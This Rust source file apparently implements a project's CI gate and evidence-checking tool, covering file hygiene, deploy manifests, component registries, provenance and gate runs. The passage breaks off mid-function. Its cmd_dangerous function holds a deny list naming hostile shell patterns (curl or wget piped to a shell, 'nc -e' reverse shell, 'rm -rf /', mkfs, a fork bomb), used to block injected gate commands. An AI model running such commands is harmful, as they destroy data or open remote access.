//! FactSeal 工程工具（Rust）。目标：把 scripts/*.py 的门禁/证据工具逐步以 Rust 重写，
//! 每移植一项与 Python 版对拍（输出/退出码一致）后再切换调用方。
//!
//! 已移植：file-hygiene · promise-strength · deploy-manifest · registry-check · blast-radius ·
//! provenance(write|verify|bind) · gates(<stage> [--list] [--freeze]) · coverage-check · po-check ·
//! expected-check · gaps-check · kani-reach · proof-roadmap · proof-receipt · progress ·
//! evidence-receipt · axiom-audit · mcp-conformance · proof-check([--selftest|--write-readme]) ·
//! md2docx(<in.md> <out.docx>) · kani-harnesses（供 kani*.sh 解析清单） · axiom-scan（Lean sorry/未登记公理静态扫描）。
//! 说明：registry/gates 的 TOML 用手写最小子集解析（仅本项目格式），避免引入 toml crate。

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, ExitCode};

use serde_json::{json, Value};
use sha2::{Digest, Sha256};

mod release_assess;

const MAX_KB: u64 = 30000;
const EOL_EXTS: &[&str] = &[
    ".rs", ".toml", ".sh", ".bash", ".yml", ".yaml", ".js", ".mjs", ".ts", ".md", ".just",
];
const BIN_EXTS: &[&str] = &[
    ".pdf", ".png", ".jpg", ".jpeg", ".gif", ".bmp", ".ico", ".webp", ".svgz", ".zip", ".gz",
    ".tgz", ".tar", ".bz2", ".xz", ".7z", ".wasm", ".woff", ".woff2", ".ttf", ".otf", ".eot",
    ".mov", ".mp4", ".webm", ".mp3", ".wav", ".ogg", ".exe", ".so", ".dylib", ".dll", ".bin",
    ".db", ".sqlite", ".sqlite3",
];

fn root() -> PathBuf {
    std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."))
}

fn sha_hex(bytes: &[u8]) -> String {
    let mut h = Sha256::new();
    h.update(bytes);
    h.finalize().iter().map(|x| format!("{x:02x}")).collect()
}

fn sha_file(p: &Path) -> String {
    fs::read(p).map(|b| sha_hex(&b)).unwrap_or_default()
}

fn git_files(args: &[&str]) -> Vec<String> {
    match Command::new("git").args(args).output() {
        Ok(o) => String::from_utf8_lossy(&o.stdout)
            .lines()
            .filter(|l| !l.trim().is_empty())
            .map(|s| s.to_string())
            .collect(),
        Err(_) => Vec::new(),
    }
}

fn select_files() -> Vec<String> {
    let scope = std::env::var("GATES_SCOPE").unwrap_or_else(|_| "all-files".into());
    if scope == "staged" {
        git_files(&["diff", "--cached", "--name-only", "--diff-filter=ACMR"])
    } else {
        git_files(&["ls-files"])
    }
}

fn is_binary(path: &str) -> bool {
    let low = path.to_lowercase();
    if BIN_EXTS.iter().any(|e| low.ends_with(e)) {
        return true;
    }
    match fs::read(path) {
        Ok(b) => b.iter().take(1024).any(|&x| x == 0),
        Err(_) => true,
    }
}

fn file_hygiene() -> ExitCode {
    let scope = std::env::var("GATES_SCOPE").unwrap_or_else(|_| "all-files".into());
    let files = select_files();
    let mut errors: Vec<String> = Vec::new();
    let mut seen: HashMap<String, String> = HashMap::new();
    for p in &files {
        let path = Path::new(p);
        if !path.exists() {
            continue;
        }
        if let Ok(md) = fs::metadata(path) {
            let kb = md.len() / 1024;
            if kb > MAX_KB {
                errors.push(format!("{p}: 文件过大 {kb}KB > {MAX_KB}KB"));
            }
        }
        let low = p.to_lowercase();
        if let Some(prev) = seen.get(&low) {
            if prev != p {
                errors.push(format!("大小写冲突: {prev} vs {p}"));
            }
        }
        seen.insert(low, p.clone());
        if is_binary(p) {
            continue;
        }
        let data = match fs::read_to_string(p) {
            Ok(d) => d,
            Err(_) => continue,
        };
        for (i, line) in data.lines().enumerate() {
            let n = i + 1;
            if line.starts_with("<<<<<<<")
                || line.starts_with(">>>>>>>")
                || line.trim_end() == "======="
            {
                errors.push(format!("{p}:{n}: 合并冲突标记"));
            }
            if line != line.trim_end() {
                errors.push(format!("{p}:{n}: 行尾空白"));
            }
        }
        let pl = p.to_lowercase();
        if !data.is_empty() && EOL_EXTS.iter().any(|e| pl.ends_with(e)) && !data.ends_with('\n') {
            errors.push(format!("{p}: 缺少文件末尾换行"));
        }
        if pl.ends_with(".json") && serde_json::from_str::<Value>(&data).is_err() {
            errors.push(format!("{p}: JSON 解析失败"));
        }
    }
    if errors.is_empty() {
        println!("[hygiene] OK（{} 文件，scope={scope}）", files.len());
        ExitCode::SUCCESS
    } else {
        for e in errors.iter().take(50) {
            println!("HYGIENE: {e}");
        }
        println!("[hygiene] {} 处问题（scope={scope}）", errors.len());
        ExitCode::FAILURE
    }
}

fn promise_strength() -> ExitCode {
    let r = root();
    let p_ids: HashSet<String> = fs::read_to_string(r.join("proofs/promises.tsv"))
        .map(|t| {
            t.lines()
                .skip(1)
                .filter_map(|l| {
                    l.split('\t')
                        .next()
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(String::from)
                })
                .collect()
        })
        .unwrap_or_default();
    let strength = r.join("proofs/promise_strength.tsv");
    if !strength.exists() {
        println!("[strength][FAIL] 缺 proofs/promise_strength.tsv");
        return ExitCode::FAILURE;
    }
    let ok_strength = [
        "model",
        "compiled",
        "conditional",
        "arithmetic",
        "tested",
        "heuristic",
    ];
    let ok_dir = ["forward", "backward", "both"];
    let mut seen: Vec<String> = Vec::new();
    let mut err = false;
    let text = fs::read_to_string(&strength).unwrap_or_default();
    for line in text.lines().skip(1) {
        let c: Vec<&str> = line.split('\t').collect();
        if c.len() < 3 {
            println!("[strength][FAIL] 行形状不足：{line:?}");
            err = true;
            continue;
        }
        let (pid, st, di) = (c[0].trim(), c[1].trim(), c[2].trim());
        if !p_ids.contains(pid) {
            println!("[strength][FAIL] 孤儿标签（非 promises.tsv 的 id）：{pid}");
            err = true;
        }
        if !ok_strength.contains(&st) {
            println!("[strength][FAIL] {pid} strength 非法/空：{st:?}");
            err = true;
        }
        if !ok_dir.contains(&di) {
            println!("[strength][FAIL] {pid} direction 非法/空：{di:?}");
            err = true;
        }
        seen.push(pid.to_string());
    }
    if seen.iter().collect::<HashSet<_>>().len() != seen.len() {
        println!("[strength][FAIL] 存在重复 id");
        err = true;
    }
    let seen_set: HashSet<String> = seen.iter().cloned().collect();
    let mut missing: Vec<&String> = p_ids.difference(&seen_set).collect();
    missing.sort();
    if !missing.is_empty() {
        println!("[strength][FAIL] 未标注的承诺：{missing:?}");
        err = true;
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!("[strength][ok] {} 条承诺强度/方向标签齐全", seen.len());
        ExitCode::SUCCESS
    }
}

fn is_lower_hex(s: &str, n: usize) -> bool {
    s.len() == n
        && s.bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

fn deploy_manifest(strict: bool) -> ExitCode {
    let r = root();
    let man = std::env::var("DEPLOY_MANIFEST")
        .map(PathBuf::from)
        .unwrap_or_else(|_| r.join("deploy/manifest.local.json"));
    if !man.exists() {
        println!("[manifest][FAIL] 缺 deploy/manifest.local.json");
        return ExitCode::FAILURE;
    }
    let m: Value = match fs::read_to_string(&man)
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
    {
        Some(v) => v,
        None => {
            println!("[manifest][FAIL] JSON 解析失败");
            return ExitCode::FAILURE;
        }
    };
    let mut err = false;
    for k in [
        "env",
        "commit",
        "storage",
        "db",
        "addr",
        "health",
        "backup_dir",
        "rollback",
    ] {
        match m.get(k) {
            None => {
                println!("[manifest][FAIL] 缺字段 {k}");
                err = true;
            }
            Some(Value::String(s)) if s.trim().is_empty() => {
                println!("[manifest][FAIL] 缺字段 {k}");
                err = true;
            }
            _ => {}
        }
    }
    let storage = m.get("storage").and_then(Value::as_str).unwrap_or("");
    if storage != "sqlite" && storage != "postgres" {
        println!("[manifest][FAIL] storage 非法：{storage}");
        err = true;
    }
    let commit = m.get("commit").and_then(Value::as_str).unwrap_or("");
    if !is_lower_hex(commit, 40) {
        println!("[manifest][FAIL] commit 非 40 位十六进制");
        err = true;
    }
    let health_ok = matches!(
        m.get("health"),
        Some(Value::Array(a))
            if !a.is_empty() && a.iter().all(|h| h.as_str().is_some_and(|s| s.starts_with('/')))
    );
    if !health_ok {
        println!("[manifest][FAIL] health 须为以 / 开头的路径列表");
        err = true;
    }
    let rollback = m.get("rollback").and_then(Value::as_str).unwrap_or("");
    if !r.join(rollback).is_file() {
        println!("[manifest][FAIL] rollback 脚本不存在：{rollback}");
        err = true;
    }
    match m.get("artifact_sha256") {
        None => {
            println!("[manifest][FAIL] 缺字段 artifact_sha256（产物需与 provenance 绑定）");
            err = true;
        }
        Some(v) => {
            if strict && !is_lower_hex(v.as_str().unwrap_or(""), 64) {
                println!("[manifest][FAIL] 部署准入：artifact_sha256 须为 64 位小写十六进制（与 provenance 绑定）");
                err = true;
            }
        }
    }
    if strict {
        let head = Command::new("git")
            .args(["rev-parse", "HEAD"])
            .output()
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
            .unwrap_or_default();
        if commit != head {
            println!("[manifest][FAIL] 部署准入失败：manifest.commit={commit} != HEAD={head}");
            err = true;
        }
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!(
            "[manifest][ok] manifest 结构{}",
            if strict {
                "且 reviewed commit 匹配"
            } else {
                "合法"
            }
        );
        ExitCode::SUCCESS
    }
}

// ---------- 手写最小 TOML 子集解析 ----------
/// 解析 TOML 基本字符串（处理 " \\ 及 \n \t \r 转义）；输入是 `= ` 之后的值。
fn toml_str(v: &str) -> String {
    let v = v.trim();
    if let Some(rest) = v.strip_prefix('"') {
        let mut out = String::new();
        let mut chars = rest.chars();
        while let Some(c) = chars.next() {
            match c {
                '"' => break,
                '\\' => {
                    if let Some(n) = chars.next() {
                        out.push(match n {
                            'n' => '\n',
                            't' => '\t',
                            'r' => '\r',
                            '"' => '"',
                            '\\' => '\\',
                            other => other,
                        });
                    }
                }
                _ => out.push(c),
            }
        }
        out
    } else {
        v.to_string()
    }
}

fn toml_array(v: &str) -> Vec<String> {
    let t = v.trim();
    if t == "[]" {
        return Vec::new();
    }
    let inner = t
        .strip_prefix('[')
        .and_then(|s| s.strip_suffix(']'))
        .unwrap_or("");
    inner
        .split(',')
        .map(|x| x.trim().trim_matches('"').to_string())
        .filter(|s| !s.is_empty())
        .collect()
}

#[derive(Default, Clone)]
struct Comp {
    name: String,
    path: String,
    entry: String,
    depends_on: Vec<String>,
    evidence: Vec<String>,
    boundary: String,
    decommission: String,
}

fn parse_registry(path: &Path) -> Vec<Comp> {
    let mut out: Vec<Comp> = Vec::new();
    let mut cur: Option<Comp> = None;
    for line in fs::read_to_string(path).unwrap_or_default().lines() {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        if l == "[[component]]" {
            if let Some(c) = cur.take() {
                out.push(c);
            }
            cur = Some(Comp::default());
            continue;
        }
        let Some(c) = cur.as_mut() else { continue };
        if let Some((k, v)) = l.split_once('=') {
            match k.trim() {
                "name" => c.name = toml_str(v),
                "path" => c.path = toml_str(v),
                "entry" => c.entry = toml_str(v),
                "depends_on" => c.depends_on = toml_array(v),
                "evidence" => c.evidence = toml_array(v),
                "boundary" => c.boundary = toml_str(v),
                "decommission" => c.decommission = toml_str(v),
                _ => {}
            }
        }
    }
    if let Some(c) = cur.take() {
        out.push(c);
    }
    out
}

fn registry_check() -> ExitCode {
    let r = root();
    let reg = parse_registry(&r.join("registry/components.toml"));
    if reg.is_empty() {
        println!("[registry][FAIL] registry/components.toml 无 component");
        return ExitCode::FAILURE;
    }
    let ids: Vec<String> = reg.iter().map(|c| c.name.clone()).collect();
    if ids.iter().collect::<HashSet<_>>().len() != ids.len() {
        println!("[registry][FAIL] 组件 id 重复");
        return ExitCode::FAILURE;
    }
    let idset: HashSet<String> = ids.iter().cloned().collect();
    let mut err = false;
    for c in &reg {
        for (k, val) in [
            ("name", &c.name),
            ("path", &c.path),
            ("entry", &c.entry),
            ("boundary", &c.boundary),
            ("decommission", &c.decommission),
        ] {
            if val.trim().is_empty() {
                println!("[registry][FAIL] {} 缺字段 {k}", c.name);
                err = true;
            }
        }
        if !r.join(&c.path).is_dir() {
            println!("[registry][FAIL] {} path 不存在：{}", c.name, c.path);
            err = true;
        }
        if !r.join(&c.entry).is_file() {
            println!("[registry][FAIL] {} entry 不存在：{}", c.name, c.entry);
            err = true;
        }
        for e in &c.evidence {
            if !r.join(e).exists() {
                println!("[registry][FAIL] {} evidence 不存在：{e}", c.name);
                err = true;
            }
        }
        for d in &c.depends_on {
            if !idset.contains(d) {
                println!("[registry][FAIL] {} 依赖未知组件：{d}", c.name);
                err = true;
            }
        }
    }
    if !r.join("docs/PACKAGE_CONTRACT.md").is_file() {
        println!("[registry][FAIL] 缺包契约模板 docs/PACKAGE_CONTRACT.md（25.2）");
        err = true;
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!("[registry][ok] {} 组件 registry/包契约一致", reg.len());
        ExitCode::SUCCESS
    }
}

fn blast_radius() -> ExitCode {
    let r = root();
    let reg: HashSet<String> = parse_registry(&r.join("registry/components.toml"))
        .into_iter()
        .map(|c| c.name)
        .collect();
    let br_path = r.join("proofs/blast_radius.json");
    if !br_path.exists() {
        println!("[blast][FAIL] 缺 proofs/blast_radius.json");
        return ExitCode::FAILURE;
    }
    let v: Value = match fs::read_to_string(&br_path)
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
    {
        Some(v) => v,
        None => {
            println!("[blast][FAIL] JSON 解析失败");
            return ExitCode::FAILURE;
        }
    };
    let comps: Vec<Value> = v
        .get("components")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let names: Vec<String> = comps
        .iter()
        .map(|c| {
            c.get("name")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string()
        })
        .collect();
    if names.iter().collect::<HashSet<_>>().len() != names.len() {
        println!("[blast][FAIL] 组件名重复");
        return ExitCode::FAILURE;
    }
    let nset: HashSet<String> = names.iter().cloned().collect();
    if nset != reg {
        let miss: Vec<&String> = reg.difference(&nset).collect();
        let extra: Vec<&String> = nset.difference(&reg).collect();
        println!("[blast][FAIL] 与 registry 不一致：缺 {miss:?} 多 {extra:?}");
        return ExitCode::FAILURE;
    }
    let mut err = false;
    for c in &comps {
        let name = c.get("name").and_then(Value::as_str).unwrap_or("?");
        for k in ["can_break", "cannot_break"] {
            let ok = c
                .get(k)
                .and_then(Value::as_array)
                .is_some_and(|a| !a.is_empty());
            if !ok {
                println!("[blast][FAIL] {name} {k} 为空");
                err = true;
            }
        }
        if c.get("proof_boundary")
            .and_then(Value::as_str)
            .map(str::trim)
            .unwrap_or("")
            .is_empty()
        {
            println!("[blast][FAIL] {name} 缺 proof_boundary");
            err = true;
        }
        if let Some(links) = c.get("links").and_then(Value::as_array) {
            for l in links.iter().filter_map(Value::as_str) {
                if !r.join(l).exists() {
                    println!("[blast][FAIL] {name} link 不存在：{l}");
                    err = true;
                }
            }
        }
    }
    if !r.join("docs/BLAST_RADIUS.md").is_file() {
        println!("[blast][FAIL] 缺 docs/BLAST_RADIUS.md");
        err = true;
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!(
            "[blast][ok] {} 组件 blast radius 与 registry 一致",
            comps.len()
        );
        ExitCode::SUCCESS
    }
}

/// CI 可观测性：GitHub Actions 下把失败原因发成 annotation，
/// 只读 API 即可看到是哪道门禁红，不必下载日志。本地运行不输出。
/// 只增加可见性，不改变任何判定与退出码（不放宽闸门）。
/// 取输出尾部并转义成 annotation 单行（% 先转义，换行用 %0A）。
fn annotation_tail(text: &str) -> String {
    let tail: String = text
        .chars()
        .rev()
        .take(1500)
        .collect::<String>()
        .chars()
        .rev()
        .collect();
    tail.replace('%', "%25")
        .replace('\r', "%0D")
        .replace('\n', "%0A")
}

fn gh_error(msg: &str) {
    if std::env::var_os("GITHUB_ACTIONS").is_some() {
        println!("::error::{msg}");
    }
}

// ---------- provenance ----------
fn provenance_build() -> Value {
    let r = root();
    let commit = Command::new("git")
        .args(["rev-parse", "HEAD"])
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_else(|_| "unknown".into());
    let rustc = Command::new("rustc")
        .arg("--version")
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_else(|_| "unknown".into());
    let lean = fs::read_to_string(r.join("lean/lean-toolchain"))
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    let receipt = fs::read_to_string(r.join("proofs/proof-receipt.json"))
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .and_then(|v| {
            v.get("source_hash")
                .and_then(Value::as_str)
                .map(String::from)
        })
        .unwrap_or_default();
    json!({
        "commit": commit,
        "cargo_lock": sha_file(&r.join("Cargo.lock")),
        "toolchain": { "rustc": rustc, "lean": lean },
        "registry_digest": sha_file(&r.join("registry/components.toml")),
        "receipt_source_hash": receipt,
    })
}

fn provenance_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let prov = r.join("proofs/provenance.json");
    let action = sub.first().map(String::as_str).unwrap_or("verify");
    match action {
        "write" => {
            let _ = fs::create_dir_all(r.join("proofs"));
            if let Ok(s) = serde_json::to_string_pretty(&provenance_build()) {
                let _ = fs::write(&prov, format!("{s}\n"));
            }
            println!("[prov] wrote proofs/provenance.json");
            ExitCode::SUCCESS
        }
        "bind" => {
            let path = if sub.get(1).map(String::as_str) == Some("--artifact") {
                sub.get(2).cloned()
            } else {
                sub.get(1).cloned()
            };
            let Some(path) = path else {
                return ExitCode::from(2);
            };
            let art = PathBuf::from(&path);
            if !art.exists() {
                println!("[prov][FAIL] 产物不存在：{path}");
                return ExitCode::FAILURE;
            }
            let mut old: Value = fs::read_to_string(&prov)
                .ok()
                .and_then(|t| serde_json::from_str(&t).ok())
                .unwrap_or_else(provenance_build);
            let sha = sha_file(&art);
            if let Value::Object(o) = &mut old {
                o.insert("artifact".into(), Value::String(path));
                o.insert("artifact_sha256".into(), Value::String(sha.clone()));
            }
            if let Ok(s) = serde_json::to_string_pretty(&old) {
                let _ = fs::write(&prov, format!("{s}\n"));
            }
            println!("[prov] bound artifact sha256={sha}");
            ExitCode::SUCCESS
        }
        _ => {
            if !prov.exists() {
                println!("[prov][FAIL] 缺 proofs/provenance.json（先 write）");
                return ExitCode::FAILURE;
            }
            let old: Value = fs::read_to_string(&prov)
                .ok()
                .and_then(|t| serde_json::from_str(&t).ok())
                .unwrap_or(Value::Null);
            let new = provenance_build();
            let keys = [
                "cargo_lock",
                "toolchain",
                "registry_digest",
                "receipt_source_hash",
            ];
            let stale: Vec<&str> = keys
                .iter()
                .copied()
                .filter(|k| old.get(*k) != new.get(*k))
                .collect();
            if !stale.is_empty() {
                println!("[prov][FAIL] provenance 陈旧（需重写）：{stale:?}");
                for k in &stale {
                    println!(
                        "[prov][FAIL] {k}: 存档={} 当前={}",
                        old.get(*k).cloned().unwrap_or(Value::Null),
                        new.get(*k).cloned().unwrap_or(Value::Null)
                    );
                }
                gh_error(&format!(
                    "provenance 陈旧（需重写）：{stale:?} 存档toolchain={} 当前toolchain={}",
                    old.get("toolchain").cloned().unwrap_or(Value::Null),
                    new.get("toolchain").cloned().unwrap_or(Value::Null)
                ));
                return ExitCode::FAILURE;
            }
            println!("[prov][ok] provenance 与 lock/toolchain/registry/receipt 一致");
            ExitCode::SUCCESS
        }
    }
}

// ---------- gates（单一门禁事实源运行器，等价 scripts/gates.py） ----------
#[derive(Default, Clone)]
struct Gate {
    name: String,
    desc: String,
    cmd: String,
    stage: String,
    scope: String,
    required: bool,
}

fn parse_gates(path: &Path) -> Vec<Gate> {
    let mut out: Vec<Gate> = Vec::new();
    let mut cur: Option<Gate> = None;
    for line in fs::read_to_string(path).unwrap_or_default().lines() {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        if l == "[[gate]]" {
            if let Some(g) = cur.take() {
                out.push(g);
            }
            cur = Some(Gate {
                stage: "both".into(),
                scope: "all-files".into(),
                required: true,
                ..Default::default()
            });
            continue;
        }
        let Some(g) = cur.as_mut() else { continue };
        if let Some((k, v)) = l.split_once('=') {
            match k.trim() {
                "name" => g.name = toml_str(v),
                "desc" => g.desc = toml_str(v),
                "cmd" => g.cmd = toml_str(v),
                "stage" => g.stage = toml_str(v),
                "scope" => g.scope = toml_str(v),
                "required" => g.required = v.trim() == "true",
                _ => {}
            }
        }
    }
    if let Some(g) = cur.take() {
        out.push(g);
    }
    out
}

fn req_str(b: bool) -> &'static str {
    if b {
        "True"
    } else {
        "False"
    }
}

fn gates_fingerprint(gates: &[Gate]) -> String {
    let recs: BTreeSet<String> = gates
        .iter()
        .map(|g| {
            format!(
                "{}\t{}\t{}\t{}\t{}",
                g.name,
                g.cmd,
                g.stage,
                g.scope,
                req_str(g.required)
            )
        })
        .collect();
    let joined = recs.into_iter().collect::<Vec<_>>().join("\n");
    sha_hex(joined.as_bytes())
}

fn gates_freeze(r: &Path, gates: &[Gate]) -> ExitCode {
    let lock = r.join("gates.lock");
    let body = format!("{{\n  \"sha256\": \"{}\"\n}}\n", gates_fingerprint(gates));
    let _ = fs::write(&lock, body);
    println!("[gates] gates.lock 已更新");
    ExitCode::SUCCESS
}

fn gates_verify(r: &Path, gates: &[Gate]) -> bool {
    let lock = r.join("gates.lock");
    if !lock.is_file() {
        println!(
            "[gates][FAIL] 缺 gates.lock（运行 ./target/debug/factseal-xtask gates --freeze 生成；变更 gates.toml cmd 须显式重生成，配合 CODEOWNERS 防 PR 注入）"
        );
        return false;
    }
    let got = fs::read_to_string(&lock)
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .and_then(|v| v.get("sha256").and_then(Value::as_str).map(String::from))
        .unwrap_or_default();
    if got != gates_fingerprint(gates) {
        println!(
            "[gates][FAIL] gates.toml 的 cmd 已变更但 gates.lock 未更新（防 PR 静默改门禁命令；请审查后 gates.py --freeze）"
        );
        return false;
    }
    true
}

fn gates_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    let gates = parse_gates(&r.join("gates.toml"));
    let stage = sub.first().map(String::as_str).unwrap_or("all");
    if sub.iter().any(|a| a == "--list") {
        for g in &gates {
            println!(
                "{:<16} stage={:<11} scope={:<10} required={:<5} :: {}",
                g.name,
                g.stage,
                g.scope,
                req_str(g.required),
                g.desc
            );
        }
        return ExitCode::SUCCESS;
    }
    if sub.iter().any(|a| a == "--freeze") {
        return gates_freeze(&r, &gates);
    }
    if !gates_verify(&r, &gates) {
        return ExitCode::FAILURE;
    }
    let scope_env = if stage == "pre-commit" {
        "staged"
    } else {
        "all-files"
    };
    let mut ran = 0usize;
    let mut failed: Vec<String> = Vec::new();
    for g in &gates {
        if stage != "all" && g.stage != stage && g.stage != "both" {
            continue;
        }
        println!("\n== [{}] {}", g.name, g.cmd);
        if let Some(why) = cmd_dangerous(&g.cmd) {
            ran += 1;
            println!(
                "[FAIL] {} 命中危险命令模式（{why}），拒绝执行（fail-closed，防 gates.toml 注入）",
                g.name
            );
            if g.required {
                failed.push(g.name.clone());
            }
            continue;
        }
        let out = Command::new("sh")
            .arg("-c")
            .arg(&g.cmd)
            .current_dir(&r)
            .env("GATES_SCOPE", scope_env)
            .output();
        let (rc, text) = match &out {
            Ok(o) => {
                print!("{}", String::from_utf8_lossy(&o.stdout));
                eprint!("{}", String::from_utf8_lossy(&o.stderr));
                (
                    o.status.code().unwrap_or(-1),
                    format!(
                        "{}{}",
                        String::from_utf8_lossy(&o.stdout),
                        String::from_utf8_lossy(&o.stderr)
                    ),
                )
            }
            Err(_) => (-1, String::new()),
        };
        ran += 1;
        if rc != 0 {
            if g.required {
                failed.push(g.name.clone());
                println!("[FAIL] {}", g.name);
                gh_error(&format!(
                    "gate {} FAILED rc={rc} 输出尾部: {}",
                    g.name,
                    annotation_tail(&text)
                ));
            } else {
                println!("[warn] {}（非必需，不阻断）", g.name);
            }
        }
    }
    println!("\n[gates:{stage}] ran={ran} failed={}", failed.len());
    if !failed.is_empty() {
        let list = failed
            .iter()
            .map(|s| format!("'{s}'"))
            .collect::<Vec<_>>()
            .join(", ");
        println!("FAILED: [{list}]");
        gh_error(&format!("gates FAILED: [{list}]"));
        return ExitCode::FAILURE;
    }
    ExitCode::SUCCESS
}

/// 危险命令模式拒绝：门禁命令本应是 cargo / ./target/debug/factseal-xtask / bash scripts/… / node 等受控调用；
/// 一旦出现「下载即执行 / 命令替换 / 破坏性操作」等明显注入特征，直接拒绝执行（fail-closed），
/// 即便 gates.toml 被篡改也无法借门禁执行任意命令。
fn cmd_dangerous(cmd: &str) -> Option<&'static str> {
    let c = cmd.to_lowercase();
    const PATS: &[(&str, &str)] = &[
        ("$(", "命令替换 $(...)"),
        ("`", "反引号命令替换"),
        ("| sh", "管道进 sh"),
        ("|sh", "管道进 sh"),
        ("| bash", "管道进 bash"),
        ("|bash", "管道进 bash"),
        ("curl ", "curl 下载"),
        ("wget ", "wget 下载"),
        ("rm -rf /", "rm -rf 根目录"),
        (">/etc", "写 /etc"),
        ("mkfs", "格式化磁盘"),
        ("nc -e", "nc 反弹 shell"),
        ("base64 -d", "base64 解码"),
        (":(){", "fork 炸弹"),
    ];
    for (p, d) in PATS {
        if c.contains(p) {
            return Some(d);
        }
    }
    None
}

fn nonempty_str(v: &Value) -> bool {
    match v {
        Value::String(s) => !s.trim().is_empty(),
        Value::Null => false,
        _ => true,
    }
}

/// 解析 coverage.toml（[[coverage]] gate/negative）。
fn parse_coverage(path: &Path) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    let mut gate = String::new();
    let mut neg = String::new();
    let mut in_cov = false;
    for line in fs::read_to_string(path).unwrap_or_default().lines() {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        if l == "[[coverage]]" {
            if in_cov {
                out.push((gate.clone(), neg.clone()));
            }
            gate.clear();
            neg.clear();
            in_cov = true;
            continue;
        }
        if let Some((k, v)) = l.split_once('=') {
            match k.trim() {
                "gate" => gate = toml_str(v),
                "negative" => neg = toml_str(v),
                _ => {}
            }
        }
    }
    if in_cov {
        out.push((gate, neg));
    }
    out
}

/// 门禁 ↔ 负向样本双向对账（Rust 实现替代 scripts/coverage_check.py）。
fn coverage_check() -> ExitCode {
    let r = root();
    let gates: Vec<String> = parse_gates(&r.join("gates.toml"))
        .into_iter()
        .map(|g| g.name)
        .collect();
    let cov = parse_coverage(&r.join("coverage.toml"));
    let cov_map: HashMap<String, String> = cov.iter().cloned().collect();
    let mut err = false;
    for g in &gates {
        match cov_map.get(g) {
            None => {
                println!("[coverage][FAIL] 门禁 `{g}` 未登记负向样本");
                err = true;
            }
            Some(n) if n.trim().is_empty() => {
                println!("[coverage][FAIL] 门禁 `{g}` 的 negative 为空");
                err = true;
            }
            _ => {}
        }
    }
    for (g, _) in &cov {
        if !gates.contains(g) {
            println!("[coverage][FAIL] 孤儿覆盖项 `{g}`（不在 gates.toml）");
            err = true;
        }
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!("[coverage][ok] {} 门禁与负向样本一一对应", gates.len());
        ExitCode::SUCCESS
    }
}

/// panic/溢出 PO 清单校验（Rust 实现替代 scripts/po_check.py）。
fn po_check() -> ExitCode {
    let r = root();
    let doc: Value = fs::read_to_string(r.join("proofs/po.json"))
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or(Value::Null);
    let items = doc
        .get("items")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let req = ["id", "file", "snippet", "kind", "reason", "covered_by"];
    let kinds = ["no-panic", "no-wrap", "overflow"];
    let mut err = false;
    let mut ids: Vec<String> = Vec::new();
    for it in &items {
        let id = it
            .get("id")
            .and_then(Value::as_str)
            .unwrap_or("?")
            .to_string();
        for k in req {
            if it.get(k).map(nonempty_str).map(|b| !b).unwrap_or(true) {
                println!("[po][FAIL] {id} 缺字段 {k}");
                err = true;
            }
        }
        let kind = it.get("kind").and_then(Value::as_str).unwrap_or("");
        if !kinds.contains(&kind) {
            println!("[po][FAIL] {id} kind 非法：{kind}");
            err = true;
        }
        let file = it.get("file").and_then(Value::as_str).unwrap_or("");
        let f = r.join(file);
        if !f.exists() {
            println!("[po][FAIL] {id} 文件不存在：{file}");
            err = true;
        } else if !fs::read_to_string(&f)
            .unwrap_or_default()
            .contains(it.get("snippet").and_then(Value::as_str).unwrap_or(""))
        {
            println!(
                "[po][FAIL] {id} snippet 未在源码找到：{}",
                it.get("snippet").and_then(Value::as_str).unwrap_or("")
            );
            err = true;
        }
        ids.push(id);
    }
    if ids.iter().collect::<HashSet<_>>().len() != ids.len() {
        println!("[po][FAIL] 存在重复 id");
        err = true;
    }
    if err {
        ExitCode::FAILURE
    } else {
        println!(
            "[po][ok] {} 条 PO（no-panic/no-wrap/overflow）合法且定位到真实源码",
            items.len()
        );
        ExitCode::SUCCESS
    }
}

/// Expected Kani 校验（Rust 实现替代 scripts/expected_check.py）。
fn expected_check() -> ExitCode {
    let r = root();
    let read_json = |p: &str| -> Value {
        fs::read_to_string(r.join(p))
            .ok()
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or(Value::Null)
    };
    let kani_list = read_json("crates/core/kani-list.json");
    let mut harnesses: Vec<String> = Vec::new();
    if let Some(o) = kani_list.get("harnesses").and_then(Value::as_object) {
        for arr in o.values() {
            for h in arr.as_array().into_iter().flatten() {
                if let Some(s) = h.as_str() {
                    harnesses.push(s.to_string());
                }
            }
        }
    }
    let exp_doc = read_json("proofs/expected_kani.json");
    let exp: HashMap<String, String> = exp_doc
        .get("harnesses")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(|h| {
                    Some((
                        h.get("name")?.as_str()?.to_string(),
                        h.get("expected")?.as_str()?.to_string(),
                    ))
                })
                .collect()
        })
        .unwrap_or_default();
